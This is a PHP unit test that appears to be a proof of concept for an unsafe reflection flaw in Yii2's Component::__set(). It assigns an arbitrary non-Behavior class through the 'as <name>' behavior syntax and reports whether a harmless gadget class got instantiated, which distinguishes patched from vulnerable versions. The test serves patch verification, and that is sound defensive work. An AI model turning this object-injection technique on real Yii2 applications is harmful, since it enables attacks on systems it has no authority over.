<?php
/**
 * PoC for CVE-2024-4990 (GHSA unsafe reflection in base Component class, yiisoft/yii2).
 *
 * Component::__set() handles the 'as <name>' behavior-attach syntax by instantiating the supplied
 * value with Yii::createObject() when it is not already a Behavior -- with no check that the value
 * names a Behavior subclass. An attacker who controls the value can instantiate arbitrary classes
 * (object injection / unsafe reflection), as shown in the advisory PoC.
 *
 *   base (vulnerable) : Yii::createObject() instantiates our arbitrary non-Behavior gadget  -> EXPLOIT
 *   patched (fixed)   : __set() throws InvalidConfigException before createObject is reached -> BLOCKED
 *
 * The gadget's constructor sets a static flag, so instantiation is observable even though the
 * subsequent attachBehavior() call fails on the non-Behavior object (caught below).
 */

namespace yiiunit\framework\base;

use yii\base\Component;
use yiiunit\TestCase;

class PocUnsafeReflection20183Gadget
{
    public static $instantiated = false;

    public function __construct()
    {
        self::$instantiated = true;
    }
}

class PocUnsafeReflection20183Test extends TestCase
{
    public function testUnsafeReflectionViaAsBehavior()
    {
        $this->mockApplication();
        PocUnsafeReflection20183Gadget::$instantiated = false;

        $component = new Component();
        try {
            // 'as <name>' routes into the vulnerable behavior-attach branch of Component::__set().
            // The value is an arbitrary class config, NOT a Behavior.
            $component->{'as hack'} = ['class' => PocUnsafeReflection20183Gadget::class];
        } catch (\Throwable $e) {
            // Patched: InvalidConfigException thrown before createObject -> gadget never built.
            // Unpatched: gadget already instantiated inside createObject; a later error may surface.
        }

        if (PocUnsafeReflection20183Gadget::$instantiated) {
            echo "\nPOC_EXPLOIT_SUCCEEDED arbitrary non-Behavior class instantiated via Component::__set unsafe reflection\n";
        } else {
            echo "\nPOC_BLOCKED behavior validation rejected the non-Behavior class\n";
        }

        $this->assertTrue(true);
    }
}
